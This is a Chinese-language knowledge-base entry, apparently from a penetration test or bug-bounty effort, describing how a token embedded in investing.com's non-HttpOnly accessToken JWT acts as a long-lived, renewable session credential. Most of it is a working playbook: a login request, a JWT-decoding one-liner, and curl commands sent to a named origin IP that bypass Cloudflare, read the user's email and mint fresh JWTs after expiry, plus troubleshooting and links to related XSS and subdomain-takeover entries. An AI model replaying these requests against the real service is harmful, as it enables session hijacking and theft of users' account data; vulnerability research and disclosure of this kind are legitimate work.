# accessToken JWT 内嵌 UapiToken claim = 可独立使用的长期会话凭据

## 一句话

www 登录后下发的 `accessToken` 是一枚 **非 HttpOnly** 的 HS256 JWT（exp = iat+3600）。
它的 payload 里带一个 claim `UapiToken`（与 `ses_id` 同结构同长度、每次登录轮换），
该串**本身就是一枚独立会话凭据**：

- 当 `ses-id` 头打 `api.investing.com/api/users/info` → 200，返回本人 userId/姓名/邮箱/settings；
- 投给 `investing.auth.Auth/Login`（Type=UAPI）→ 200，换发全新签名 JWT；
- 有效期独立，**JWT 自身 exp 过期 1.4~4.8 小时后仍有效**。

即：任何能读到 accessToken 的途径（XSS / SSR HTML 明文 / Cookie 导出）都等于拿到
「超出令牌自身 1 小时寿命、可无限续期」的 API 身份。

## 前置条件

| 项 | 说明 |
|---|---|
| 会话 | 一个有效的 www 登录会话（受控账号即可；弱口令/口令填充/任何已有会话均可） |
| 读 accessToken | 该 Cookie **非 HttpOnly**；XSS / 浏览器脚本 / 服务端 SSR HTML 的 `__NEXT_DATA__` 均可读；纯 HTTP 侧从 Set-Cookie 拿 |
| 源站 LB | 已知 LB IP（本例 `35.201.99.42`），可用 IP 字面量 URL + Host 头 |
| 网络 | 有 TUN/全局代理时必须 `--noproxy '*'`，否则按 SNI 打回 Cloudflare → 假阴性 |

请求形态三要素：URL 用 IP 字面量；不发 SNI；业务主机放 `Host` 头。

## 步骤 0 — 登录，取 accessToken 并解出 UapiToken

```http
POST https://www.investing.com/members-admin/auth/SignInByEmail
X-Requested-With: XMLHttpRequest
Origin: https://www.investing.com
Referer: https://www.investing.com/members-admin/login
Content-Type: application/x-www-form-urlencoded

email=<ACCOUNT_EMAIL>&password=<PASSWORD>&logintoken=12345&includeTranslations=true&onAuthCompleteAction=%7B%22type%22%3A%22topBar%22%7D
```

期望：`200 / 108B  {"response":"OK"}`；Set-Cookie 同时下发 `ses_id`（HttpOnly）与 `accessToken`（非 HttpOnly，724~732B）。

解析 accessToken：

```bash
python -c "import base64,json,sys;t=sys.argv[1].split('.')[1];print(json.loads(base64.urlsafe_b64decode(t+'='*(-len(t)%4))))" '<ACCESS_TOKEN>'
```

期望 payload：

```json
{"user_id": <ID>, "jti": "<ID>", "exp": <iat+3600>, "UapiToken": "<216 字符 URL 编码串>"}
```

URL 解码后是 208 字符裸串。**raw 与解码两种形态服务端都接受**（各重复 2 次均 200）。

## 步骤 1 — UapiToken 当 ses-id 读本人资料（核心判据）

```bash
curl -sk --noproxy '*' -H 'Host: api.investing.com' \
  -H 'Accept: application/json' \
  -H 'ses-id: <UAPITOKEN>' \
  https://35.201.99.42/api/users/info
```

期望：

```
HTTP 200 / 约 415B
{"userId":<ID>,"firstName":"<REDACTED>","email":"<REDACTED>",
 "settings":{"quotes_box":...,"tech_summary_box":...,
             "time_zone_gmt":...,"time_zone_id":...,"time_zone":...}, ...}
```

## 步骤 2 — UapiToken 换发全新签名 JWT（续期原语）

```bash
curl -sk --noproxy '*' -H 'Host: auth.api.investing.com' \
  -H 'Content-Type: application/json' -H 'domain-id: www' \
  -X POST --data '{"Token":"<UAPITOKEN>","Type":"UAPI"}' \
  https://35.201.99.42/investing.auth.Auth/Login
```

期望：`200 / 约 975B`，`{"Token":"eyJhbGciOiJIUzI1NiIs..."}`，payload `user_id` 与本人一致、`exp = now+3600`。

注意 `Type` 分支差异：
- `Type: "UAPI"` → 把 opaque 串当凭据，200；
- `Type: "Session"` / `"session"` → `403 "token contains an invalid number of segments"`（该分支只收 JWT）。

## 步骤 3 — 证明寿命独立于 JWT 的 exp

保留几枚历史 accessToken，等其 `exp` 过期 1 小时以上，再用同一 UapiToken 重跑步骤 1、2。

判据：仍 `200/415B`（含 email）+ `200/975B`（新 JWT）。
→ UapiToken 的有效期不受 JWT 自身 1 小时限制；注销/令牌过期后仍可继续换票。

## 负向对照（必做）

| 输入 | 结果 |
|---|---|
| 随机 208 字符 `ses-id` | 403 `ses-id rejected` |
| UapiToken 改 1 个字符 | 403 |
| accessToken JWT 本体当 `ses-id` | 403 |
| 不带 `ses-id` 头 | 400 |

结论：200 来自凭据有效，不是服务端匿名兜底。

## 能力边界（不要越界宣称）

- 该 415B 投影**没有 phone/mobile 类字段**。本链终点 = 本人邮箱 + 设置 + 可续期 API 身份。
- UapiToken **不是通用令牌**，以下面全部拒绝：
  - `endpoints` 网关：`Authorization: Bearer <UapiToken>` → 401 `invalid auth data`
  - AppApi：`x-token: <UapiToken>` → 136B `user not exist`
  - www `members-admin`：302/0B、49B `_ERROR_SESSION_EXPIRED`、14B `Not authorized`（与无凭证同型）

## 失败原因对照

| 现象 | 原因 | 处置 |
|---|---|---|
| 403 + `cf-ray` / `server: cloudflare` | 仍在 CF 边缘 | 加 `--noproxy '*'`；URL 改 IP 字面量；不要用 `--resolve domain:443:IP` |
| 404 空体 | Host 不在该 LB 的 vhost 表 / IP 不是该链路入口 | 换 IP 或换 Host |
| 400 | 缺 `ses-id` 头 | 头名必须是 `ses-id`（短横线），不是 `ses_id` |
| 403 `ses-id rejected` | 把整个 JWT 当凭据了，或 UapiToken 已被轮换 | 重新解析 payload 取 `UapiToken`，必要时重新登录 |
| 换票 403 `invalid number of segments` | `Type` 用了 Session | 改 `Type: "UAPI"` |
| 换票 200 但 /api/users/info 缺字段 | 拿错了服务投影 | 认准 415B 的 users 服务返回 |

## 根因

- 服务端把「内部会话串」作为 JWT claim 下发给前端，同时 JWT 放在 JS 可读 Cookie 中；
- 下游 `api.investing.com` 的 users 服务把该串直接当 `ses-id` 校验；
- auth 服务的 UAPI 分支同样把该串当兑换凭据；
- 该会话串的 TTl 独立于 JWT 的 1 小时 exp，导致「短命令牌」实际上是「长期凭据的容器」。

## 关系

- 同一 auth 换票面用 Cookie `ses_id`（HttpOnly）换 JWT 的完整打法见 KB
  `investing-auth-api-sesid-to-jwt-exchange-origin-lb`（id 786）。本条是它的**补充面**：
  凭据来源不同（JWT claim 而非 HttpOnly Cookie，故 XSS 可及）、终点不同
  （`/api/users/info` 直接读邮箱资料）、且多出「寿命超出 JWT」这一判据。
- accessToken 非 HttpOnly 的跨子域读取面见同任务 `subdomain-takeover-parent-scope-nonhttponly-auth-jwt-cross-s`（id 769）。
- 能读到 accessToken 的前端面（XSS）见 `investing-www-udid-reflected-xss-inline-script-nonhttponly-a`（id 866）。

## 采集记录

2026-11-07，Windows 执行机 python311 + curl_cffi(chrome110/124) + requests，
`--noproxy`、IP 字面量 URL + Host 头、单线程 ≥1.35s、全程只读。